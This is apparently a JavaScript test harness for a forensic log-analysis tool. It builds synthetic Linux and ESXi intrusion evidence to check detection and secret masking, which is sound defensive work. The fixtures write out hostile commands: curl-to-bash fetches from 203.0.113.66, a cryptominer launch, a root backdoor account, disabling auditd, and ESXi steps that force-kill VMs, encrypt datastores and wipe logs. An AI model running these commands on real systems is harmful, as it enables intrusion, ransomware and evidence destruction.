  const at = "live_response\\process", EXE = place("running_processes_full_paths.txt", at), PS = place("ps_-eo_user_pid_ppid_pcpu_pmem_tty_stat_lstart_args.txt", at), link = (pid, to, who = "root") => `lrwxrwxrwx 1 ${who} ${who} 0 Mar 13 23:50 /proc/${pid}/exe -> ${to}`;
  const ps = (who, pid, parent, args, stat = "S") => `${who.padEnd(8)} ${String(pid).padStart(7)} ${String(parent).padStart(7)}  0.0  0.1 ?        ${stat.padEnd(4)} Fri Mar 13 23:41:${String(pid % 60).padStart(2, "0")} 2026 ${args}`;
  const exe = lines("ls: cannot read symbolic link '/proc/9/exe': No such file or directory", link(1, "/usr/lib/systemd/systemd"), link(700, "/usr/sbin/sshd (deleted)"), link(701, "/opt/app name/bin/app", "app"), link(702, "/home/sam/.local/bin/syncthing", "sam"), link(703, "/usr/bin/python3.11"),
    link(800, "/tmp/.x/helper (deleted)", "www-data"), link(801, "/dev/shm/helper"), link(802, "/memfd:a (deleted)"), link(803, "/usr/lib/.cfg/helper"));
  const head = "USER         PID    PPID %CPU %MEM TT       STAT                  STARTED COMMAND", list = lines(head, ps("root", 1, 0, "/sbin/init splash", "Ss"), ps("root", 2, 0, "[kthreadd]"), ps("root", 15, 2, "[kworker/0:1-events]", "I"), ps("root", 16, 2, "[rcu_sched]", "I"),
    ps("app", 40, 1, "[celeryd: celery@web01:MainProcess]"), ps("app", 39, 1, "migration run"), ps("sam", 41, 1, "(sd-pam)"), ps("root", 42, 1, "[kworker/1:0] <defunct>", "Z"), ps("sam", 43, 1, "/usr/bin/mysql --password=" + S),
    ps("root", 50, 1, "/bin/sh /tmp/uac-3.1.0/uac -p ir_triage /mnt"), ps("root", 51, 50, "sh -c ps -eo user,pid,ppid,pcpu,pmem,tty,stat,lstart,args"), ps("root", 52, 51, "ps -eo user,pid,ppid,pcpu,pmem,tty,stat,lstart,args", "R"),
    ps("www-data", 55, 1, "[kworker/0:2]"), ps("www-data", 56, 1, "/tmp/.x/helper -d"), ps("sam", 57, 1, "/bin/sh /tmp/uac-3.1.0/other"));
  const brief = (got) => ({ what: got.what, records: got.records, notes: got.notes || [], events: (got.events || []).map((e) => [e.t - T, e.who, e.path, e.detail, !!e.local]), rows: got.lists[0].rows.map((r) => [r.text, r.note]) });
  const out = { exe: brief(R.read(exe, EXE)), ps: brief(R.read(list, PS)), undated: brief(R.read(exe, { ...EXE, modified: 0 })), none: [R.read(lines("nothing here"), EXE), R.read(lines(head), PS)], look: R.look(list, PS).view({}).total };
  out.many = brief(R.read(lines(head, ...Array.from({ length: 900 }, (_, i) => ps("root", 100 + i, 1, "/usr/sbin/worker " + i)), ps("root", 5000, 1, "/tmp/late")), PS));
  out.many.rows = out.many.rows.slice(0, 1);
  out.knows = ["live_response\\process\\running_processes_full_paths.txt", "uac-web01-linux-1\\live_response\\process\\running_processes_full_paths.txt", "ps_-eo_user_pid_ppid_pcpu_pmem_tty_stat_lstart_args.txt", "live_response\\process\\ps_-ef.txt", "home\\sam\\running_processes_full_paths.txt"].map((p) => R.knows(p));
  out.leak = JSON.stringify(out).includes(S) || JSON.stringify(R.look(list, PS).view({})).includes(S);
  print(out);
} else if (what === "journal") {
  const entries = [{ t: T, wrong: "root", ip: OUT, times: 30, every: 1 }, { t: T + 60, in: "sam", ip: OUT, key: true }, { t: T + 70, sudo: "/usr/bin/systemctl stop auditd", who: "sam" }];
  fs.writeFileSync(path.join(rest[0], "auth"), M.auth({ host: "web01", style: "new", entries }));
  fs.writeFileSync(path.join(rest[0], "old"), M.auth({ host: "web01", style: "old", zone: 120, entries }));
  fs.writeFileSync(path.join(rest[0], "journal"), M.journal({ entries, compact: true }));
  print({ written: 3 });
} else if (what === "small") {
  // A few lines for each thing that can go wrong: what is read from them, and what is shown of them.
  const L = "Mar 13 23:41:00 web01 ", hex = (s) => [...enc.encode(s)].map((b) => b.toString(16).padStart(2, "0").toUpperCase()).join(""), A = (id, type, body, t = T) => `type=${type} msg=audit(${t}.201:${id}): ${body}`;
  const SYS = (auid) => `arch=c000003e syscall=59 success=yes exit=0 auid=${auid} uid=${auid} euid=0 comm="x" exe="/usr/bin/x" key="execs"`, UNIT = (unit) => `pid=1 uid=0 auid=4294967295 ses=4294967295 msg='unit=${unit} comm="systemd" exe="/usr/lib/systemd/systemd" hostname=? addr=? terminal=? res=success'`;
  const auditLog = place("audit.log", "var\\log\\audit"), bash = place(".bash_history", "root", { user: "root" }), shell = (...l) => l.map((s) => `2026-03-13T23:41:00Z shell[1]: [root]: ${s}`), hostd = (s) => `2026-03-13T23:41:00.000Z info hostd[1] [Originator@6876 sub=Vimsvc.ha-eventmgr] Event 1 : ${s}`;
  const SMALL = {
    auditSpace: [auditLog, [A(1, "SYSCALL", SYS(1000)), A(1, "EXECVE", `argc=3 a0="mysql" a1=${hex("--password=my " + S)} a2="db"`), A(1, "PROCTITLE", "proctitle=" + hex("mysql\0--password=my " + S + "\0db"))]],
    auditPieces: [auditLog, [A(1, "SYSCALL", SYS(1000)), A(1, "EXECVE", `argc=2 a0="x" a1_len=60 a1[0]="--pass" a1[1]="word=${S}"`)]], auditSudo: [auditLog, [A(1, "USER_CMD", `pid=1 uid=1000 auid=1000 ses=1 msg='cwd="/" cmd=${hex("mysql -pa;" + S + " db")} terminal=pts/0 res=success'`)]],
    auditAgain: [auditLog, [A(7, "SYSCALL", SYS(1000)), A(7, "EXECVE", 'argc=1 a0="id"'), A(7, "SYSCALL", SYS(1001), T + 900), A(7, "EXECVE", 'argc=1 a0="whoami"', T + 900)]],
    auditRestart: [auditLog, [A(1, "SERVICE_STOP", UNIT("rsyslog")), A(2, "SERVICE_START", UNIT("rsyslog")), A(3, "SERVICE_STOP", UNIT("auditd"), T + 60), A(4, "SERVICE_START", UNIT("auditd"), T + 90)]],
    hereDoc: [bash, ["chpasswd <<EOF", "sam:" + S, "EOF", "cat > ~/.pgpass <<'END'", "db:5432:shop:sam:" + S, "END", "cat > a.conf <<EOF", "port 80", "EOF"]], keyLooked: [bash, ['grep -r -- "-----BEGIN RSA PRIVATE KEY-----" /home', "curl http://203.0.113.66/a | sh", "history -c"]],
    coded: [bash, [`echo ${btoa("root:" + S)} | base64 -d | chpasswd`, `echo ${btoa("mysql -uroot -p" + S + " shop")} | base64 -d | sh`]], untimed: [bash, ["#" + T, "echo 'a", "b'", "systemctl stop auditd", "#" + (T + 9), "id"]],
    pamTwice: [place("auth.log"), [L + "sshd[1]: error: PAM: Authentication failure for root from 203.0.113.66", L + "sshd[1]: Failed keyboard-interactive/pam for root from 203.0.113.66 port 5 ssh2", L + "sshd[1]: message repeated 2 times: [ error: PAM: Authentication failure for root from 203.0.113.66]"]],
    pidAgain: [place("auth.log"), [L + "sshd[1]: Failed password for root from 203.0.113.66 port 5 ssh2", L + "sshd[1]: Connection closed by authenticating user root 203.0.113.66 port 5 [preauth]", L + "sshd[1]: Connection closed by authenticating user root 203.0.113.99 port 6 [preauth]"]],
    named: [place("auth.log"), [L + "sshd[1]: Failed password for invalid user a from 10.0.0.1 port 22 ssh2 from 203.0.113.66 port 5 ssh2", L + "sshd[2]: Connection closed by invalid user x 10.0.0.1 port 22 203.0.113.66 port 5 [preauth]"]],
    namedEsxi: [place("hostd.log", "var\\run\\log"), [hostd("User sam@corp.local@203.0.113.66 logged in as pyvmomi"), hostd("Cannot login a@10.0.0.1@203.0.113.66")]],
    pastedEsxi: [place("shell.log", "var\\run\\log"), shell("cat > /tmp/k <<EOF", "-----BEGIN RSA PRIVATE KEY-----", S.replace(/-/g, "") + "AAAA", "-----END RSA PRIVATE KEY-----", "EOF", "ls")], sudoNoScreen: [place("auth.log"), [L + "sudo:   sam : PWD=/home/sam ; USER=root ; COMMAND=/usr/bin/id"]],
    sudoWords: [place("auth.log"), [L + `sudo:   sam : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/mysql -pa;b|${S} shop`]],
    // A log server's own log goes from one machine to another and back. A machine that got a new name does not go back.
    passedOn: [place("auth.log"), ["web01", "db01", "web01", "db01.example.test", "web01"].map((host, i) => `Mar 13 23:41:0${i} ${host} sshd[${i}]: Accepted password for sam from 10.0.0.${i} port 5 ssh2`)],
    newName: [place("auth.log"), ["localhost", "old01", "old01", "web01", "web01"].map((host, i) => `Mar 13 23:41:0${i} ${host} sshd[${i}]: Accepted password for sam from 10.0.0.${i} port 5 ssh2`)],
  };
  print(Object.fromEntries(Object.entries(SMALL).map(([name, [where, l]]) => {
    const got = R.read(lines(...l), where), shown = R.look(lines(...l), where).view({ limit: 100, sort: "n", desc: false }).rows.map((r) => r.cells[r.cells.length - 2]), all = JSON.stringify([got, shown]);
    return [name, { events: (got.events || []).map((e) => [e.t - T, e.kind, e.who, e.host || "", e.command || e.detail]), on: (got.events || []).map((e) => e.computer || ""), computers: got.computers || [], notes: got.notes || [], list: ((got.lists || [])[0] || { rows: [] }).rows.map((r) => r.text), shown, leak: all.includes(S) || all.includes(S.replace(/-/g, "")) || all.includes(btoa("root:" + S)) }];
  })));
} else if (what === "look") {
  const out = {};
  for (const name of ["auth", "audit", "plain", "zsh", "shell", "pastedKey"]) {
    const [where, bytes] = FILES[name], s = R.look(bytes, where);
    const all = s.view({ limit: 1000, sort: "n", desc: false }), marked = s.view({ filters: { worth: ["Worth a look"] } }), found = s.view({ q: "SYSTEMCTL" });
    out[name] = { title: all.title, unit: all.unit, columns: all.columns.map((c) => c.id), total: all.total, first: all.rows[0].cells, notes: all.notes, marked: [marked.total, marked.filters], cells: marked.rows.slice(0, 4).map((r) => r.cells), found: found.total, odd: s.view({ offset: 1e9, limit: -5, sort: "x", filters: { worth: "x" } }).rows.length, leak: JSON.stringify([all, marked, found]).includes(S) };
  }
  print(out);
} else if (what === "damaged") {
  const failed = [], slow = [], uneven = [];
  let state = 7, runs = 0;
  const random = (n) => { state = (Math.imul(state, 1664525) + 1013904223) >>> 0; return state % n; };
  const run = (name, b, where, secret = false) => {
    runs++;
    const t = performance.now();
    try { const got = R.read(b, where), s = R.look(b, where); if (s) s.view({ q: "a" }); if (secret && JSON.stringify([got, s && s.view({ limit: 1000 })]).includes(S)) failed.push(name + ": a secret"); } catch (e) { failed.push(name + ": " + String(e && e.stack || e).slice(0, 200)); }
    if (performance.now() - t > 3000) slow.push([name, Math.round(performance.now() - t)]);
  };
  for (const [name, [where, bytes]] of Object.entries(FILES)) {
    const one = JSON.stringify(R.read(bytes, where));
    for (const [k, next] of [["1", () => 1], ["7", () => 7], ["odd", () => 1 + random(300)]]) { const o = R.open(where); for (let at = 0; at < bytes.length;) { const n = next(); o.push(bytes.subarray(at, at + n)); at += n; } if (JSON.stringify(o.end()) !== one) uneven.push(name + " " + k); }
    // Cut anywhere, a password is still not shown, unless the word that says what it is has gone with the rest.
    for (let i = 0; i < 25; i++) run(name + " cut", bytes.slice(0, 40 + random(bytes.length)), where, true);
    for (let i = 0; i < 40; i++) { const b = bytes.slice(); for (let k = 0; k < 1 + random(60); k++) b[random(b.length)] = random(256); run(name + " changed", b, where); }
    const n = Math.ceil(1e6 / Math.max(1, bytes.length)), many = new Uint8Array(n * bytes.length);
    for (let i = 0; i < n; i++) many.set(bytes, i * bytes.length);
    run(name + " again and again", many, where, true);
  }
  const long = (s) => enc.encode(s.repeat(Math.ceil(1e6 / s.length)));
  // The records with no maker: a name server's log, OpenVPN's, what vim remembers and the time zone.
  const more = {
    dns: [place("dnsmasq.log"), lines(...Array.from({ length: 260 }, (_, i) => `Mar 13 23:41:${String(i % 60).padStart(2, "0")} dnsmasq[7]: query[A] ${(i * 7919).toString(36).padStart(6, "0").repeat(10)}.example.net from 10.0.0.31`))],
    vpn: [place("openvpn.log"), lines("2026-03-13 23:41:00 203.0.113.66:50211 [sam] Peer Connection Initiated with [AF_INET]203.0.113.66:50211", "2026-03-13 23:42:00 203.0.113.66:50212 TLS Auth Error: Auth Username/Password verification failed for peer")],
    vim: [place(".viminfo", "root", { user: "root" }), lines("# This viminfo file was generated by Vim 8.2.", "# Command Line History (newest to oldest):", ":%s/203.0.113.66//g", `|2,0,${T},,"%s/203.0.113.66//g"`, "'0  1  0  /etc/passwd", `|4,48,1,0,${T},"/etc/passwd"`, "> ~/a.txt", `\t*\t${T}\t0`)],
    zone: [place("localtime", "etc"), enc.encode("TZif2" + "\0".repeat(39) + "TZif2" + "\0".repeat(34) + "\x01\0\0\0\x04" + "\0\0\x0e\x10\0\0CET\0\nCET-1CEST,M3.5.0,M10.5.0/3\n")],
  };
  for (const [name, [where, bytes]] of Object.entries(more)) {
    const one = JSON.stringify(R.read(bytes, where)), o = R.open(where);
    if (one === "null") failed.push(name + " is not read");
    for (let at = 0; at < bytes.length;) { const n = 1 + random(300); o.push(bytes.subarray(at, at + n)); at += n; }
    if (JSON.stringify(o.end()) !== one) uneven.push(name);
    for (let i = 0; i < 25; i++) run(name + " cut", bytes.slice(0, 1 + random(bytes.length)), where);
    for (let i = 0; i < 40; i++) { const b = bytes.slice(); for (let k = 0; k < 1 + random(60); k++) b[random(b.length)] = random(256); run(name + " changed", b, where); }
    for (const s of ["a", " ", "\n", "\"", "0", ".", "TZif2", ":%s/", "> ~/", ": !sh ", "|2,0,1773445260,,\"", "Mar 13 23:41:00 dnsmasq[7]: query[A] a.", "query: a", "2026-03-13 23:41:00 203.0.113.66:5 [a", "2026-03-13 23:41:00 a/", "CET-1"]) run(name + " " + JSON.stringify(s), long(s), where);
  }
  for (const name of ["auth", "audit", "bash", "zsh", "fish", "hostd"]) for (const [where] of [FILES[name]]) for (const s of ["a", " ", "\n", "\\\n", "\"", "=", ":", "0", "#1773445260\n", ": 1773445260:0;\\\n", "Mar 13 23:41:00 a sshd[1]: ", "Mar 13 23:41:00 a sudo: a : COMMAND=", "type=EXECVE msg=audit(1773445260.1:1): a0=\"a\" ", "2026-03-13T23:41:00Z shell[1]: [a]: ", "curl a | ", "- cmd: a\n"]) run(name + " " + JSON.stringify(s), long(s), where);
  print({ failed: failed.slice(0, 20), slow, uneven, runs });
} else if (what === "large") {
  const took = {}, time = (name, f) => { const t = performance.now(), v = f(); took[name] = Math.round(performance.now() - t); return v; };
  const line = (i) => { const t = new Date((T + i) * 1000).toISOString().slice(11, 19), d = i % 5; return `Mar ${13 + Math.floor((i + 85260) / 86400)} ${t} web01 ` + (d ? `sshd[${i}]: Failed password for root from 203.0.113.${i % 250} port 4${1000 + (i % 9000)} ssh2` : `sudo:   deploy : TTY=pts/0 ; PWD=/srv ; USER=root ; COMMAND=/usr/bin/systemctl restart app${i}`); };
  const text = Array.from({ length: 350000 }, (_, i) => line(i)).join("\n"), auth = enc.encode(text), where = place("auth.log", undefined, { modified: T + 400000 });
  const got = time("auth", () => R.read(auth, where)), s = time("index", () => R.look(auth, where));
  const found = time("search", () => s.view({ q: "restart app3000" }).total), typed = enc.encode(Array.from({ length: 300000 }, (_, i) => "ls /srv/" + i).join("\n")), hist = time("history", () => R.read(typed, place(".bash_history", "root")));
  // Every pattern on a command of 30,000 characters, made of the words that begin the patterns.
  const bits = ["a ", "; ", "|", "\"", "-p", "/tmp/", "curl ", "echo a |", "sudo -u ", "esxcli vm ", "base64 -d | ", "mysql -", "useradd -p", "smbclient -U a%", "find /var/log ", "> ", "ssh -", "$(", "systemctl stop a ", "openssl passwd ", "secretsdump a/b:", "sh -i ", "mkfifo ", "password ", "rm a ", "vmx | xargs ", "chmod ", "cd /tmp; ", "docker login -", "AAAA"];
  let worst = [0, ""];
  for (const a of bits) for (const b of ["", ...bits]) { const c = (a + b).repeat(30000).slice(0, 30000), t = performance.now(); R.judge(c); R.safe(c); const ms = performance.now() - t; if (ms > worst[0]) worst = [Math.round(ms), a + b]; }
  print({ size: auth.length, took, events: got.events.length, notes: got.notes, records: got.records, found, history: [hist.records, hist.lists[0].rows.length, hist.notes], worst });
} else if (what === "make") {
  // A Linux server somebody got in to by guessing, and an ESXi host whose machines were switched off. Each file with the
  // time it was last changed. Beside what the intruder did is what the people who work there do.
  const day = 86400, DEC = Date.parse("2025-12-31T09:00:00Z") / 1000, evil = "curl -fsSL http://203.0.113.66/a.sh | bash", stop = "systemctl stop auditd";
  const server = {
    "var/log/auth.log": [T + 7200, M.auth({ entries: [{ t: T - 900, wrong: "admin", ip: "198.51.100.23", times: 60, every: 10, unknown: true }, { t: T - 600, wrong: "deploy", ip: OUT, times: 40, every: 3 }, { t: T, in: "deploy", ip: OUT }, { t: T + 60, sudo: "/usr/bin/" + stop, who: "deploy" },
      { t: T + 90, sudo: "/usr/sbin/useradd -o -u 0 -p " + S + " sysd", who: "deploy" }, { t: T + 90, made: "sysd", uid: 0, gid: 0 }, { t: T + 3600, in: "sam", ip: "10.0.0.4", key: true }, { t: T + 3660, sudo: "/usr/bin/apt update", who: "sam" }] })],
    "var/log/auth.log.1": [T - day * 3, M.auth({ entries: [{ t: T - day * 9, in: "sam", ip: "10.0.0.4", key: true }, { t: T - day * 4, wrong: "sam", ip: "10.0.0.4" }, { t: T - day * 4 + 9, in: "sam", ip: "10.0.0.4" }] })],
    "var/log/auth.log.2": [DEC + day * 2, M.auth({ entries: [{ t: DEC, in: "sam", ip: "10.0.0.4", key: true }, { t: DEC + day, in: "sam", ip: "192.0.2.44", key: true }] })],
    "var/log/audit/audit.log": [T + 7200, M.audit({ entries: [{ t: T - 100, wrong: "deploy", ip: OUT }, { t: T, in: "deploy", ip: OUT, who: "deploy" }, { t: T + 30, run: ["bash", "-c", "cat /etc/shadow"], uid: 1000, as: 0, who: "deploy" }, { t: T + 60, sudo: stop, uid: 1000, who: "deploy" }] })],
    "home/deploy/.bash_history": [T + 300, M.history({ commands: [{ t: T + 20, text: evil }, { t: T + 60, text: "sudo " + stop }, { t: T + 120, text: "nohup /tmp/.x/kworker -o stratum+tcp://203.0.113.9:3333 &" }, { t: T + 130, text: "history -c" }] })],
    "root/.bash_history": [T + 7000, M.history({ commands: ["ls", "vim /etc/nginx/nginx.conf", "mysql -uroot -p" + S, "echo 'ssh-ed25519 AAAA x' >> /root/.ssh/authorized_keys", "curl -fsSL https://get.docker.com | sh"] })],
    "home/sam/.zsh_history": [T - day, M.history({ shell: "zsh", commands: [{ t: T - day * 4 + 60, text: "curl -fsSL https://get.docker.com | sh" }, { t: T - day * 4 + 90, text: "docker ps" }] })],
  };
  const host = {
    "var/run/log/shell.log": [T + 900, M.shell({ entries: [{ t: T - day, text: "esxcli system version get" }, { t: T + 5, text: "esxcli vm process list" }, ...[11, 12, 13].map((n, i) => ({ t: T + 10 + i, text: "esxcli vm process kill --type=force --world-id=" + n })), { t: T + 20, text: "esxcli system settings kernel set -s execInstalledOnly -v FALSE" },
      { t: T + 25, text: "chmod +x /tmp/enc" }, { t: T + 30, text: "/tmp/enc /vmfs/volumes/ds1" }, { t: T + 40, text: "vim-cmd vmsvc/snapshot.removeall 4" }, { t: T + 50, text: "rm -f /var/log/shell.log" }] })],
    "var/run/log/auth.log": [T + 900, M.auth({ style: "esxi", entries: [{ t: T, in: "root", ip: OUT }] })],
    "var/run/log/hostd.log": [T + 900, FILES.hostd[1]], "var/run/log/vobd.log": [T + 900, FILES.vobd[1]],
  };
  const out = {};
  for (const [name, files] of Object.entries({ server, host })) {
    out[name] = {};
    for (const [at, [t, bytes]] of Object.entries(files)) { const to = path.join(rest[0], name, at); fs.mkdirSync(path.dirname(to), { recursive: true }); fs.writeFileSync(to, bytes); out[name][at] = t; }
  }
  print({ ...out, T });
} else if (what === "open") {
  global.self = global;
  for (const name of ["patterns.js", "worker.js", "unpack.js"]) {
    const text = fs.readFileSync(path.resolve(root, "docs", name), "utf8");
    // JEB_MOST: as if fewer events were kept, so that no test needs 600,000.
    (0, eval)(process.env.JEB_MOST ? text.replace(/MOST_EVENTS = \d+/, "MOST_EVENTS = " + +process.env.JEB_MOST) : text);
  }
  global.TRAWL_OPEN = new Function("return (" + window.TRAWL_UNPACK.toString() + ")()")();
  require(path.resolve(root, "docs", "evidence", "weblog.js"));
  global.TRAWL_READ = { linux: R, weblog: new Function("return (" + window.TRAWL_READERS.weblog.toString() + ")()")() };
  let id = 0;
  const waiting = new Map(), ask = (type, args) => new Promise((done, fail) => { waiting.set(++id, [done, fail]); global.onmessage({ data: { type, id, ...args } }); });
  const stop = (say) => { console.error(say); process.exit(1); };
  global.postMessage = async (d) => {
    if (d.type === "error") stop(d.message);
    if (d.id) { const [done, fail] = waiting.get(d.id); return d.error ? fail(new Error(d.error)) : done(d.result); }
    if (d.type !== "done") return;
    try {
      const f = await ask("findings", {}), ev = await ask("evidence", {}), kit = await ask("toolkit", {}), table = (tool) => ask("tool", { tool, limit: 500, sort: "t", desc: false });
      const opened = {};
      for (const p of (ev.more.files || []).map((x) => x.path)) { const v = await ask("look", { path: p }); opened[p] = [v.title, v.total]; }
      const ai = {};
      for (const hide of [true, false]) ai[hide ? "hidden" : "shown"] = await ask("aiExport", { hide, size: "full" }).catch((e) => ({ refused: String(e.message) }));
      require(path.resolve(root, "web", "learn.js"));
      const learn = global.window && window.TRAWL_LEARN || globalThis.TRAWL_LEARN, csv = async (kind) => (await (await ask("csv", { kind, filters: {} })).text()).split("\r\n").filter(Boolean);
      print({ loose: f.loose, nix: f.nix, learns: Object.fromEntries(f.catalogue.rules.map((r) => [r.id, r.learn])), report: await (await ask("report", { name: "A case", learn })).text(), timeline: await csv("timeline"), found: await csv("findings"),
        findings: f.findings.map((x) => ({ rule: x.rule, folder: x.folder, name: x.name, calm: x.calm, source: x.source, event: x.event || null, said: x.said || null, when: x.when, key: x.key, names: x.names || [] })), rules: f.catalogue.rules.map((r) => r.id), evidence: ev, tools: kit.tools.filter((t) => t.n && !t.ref).map((t) => [t.id, t.n, t.files.length]),
        signins: (await table("signins")).rows.map((r) => r.cells), commands: await table("commands"), lists: (await table("lists")).rows.map((r) => r.cells), opened, ai, leak: JSON.stringify([f, ev, opened, ai]).includes(S) });
    } catch (e) { stop(String(e && e.stack || e)); }
  };
  window.JEB_WORKER();
  const files = rest.map((pair) => { const cut = pair.indexOf("="); return { file: new File([fs.readFileSync(pair.slice(0, cut))], path.posix.basename(pair.slice(cut + 1))), path: pair.slice(cut + 1) }; });
  global.onmessage({ data: { type: "load", files, rules: window.JEB_RULES, includeDeleted: false } });
}
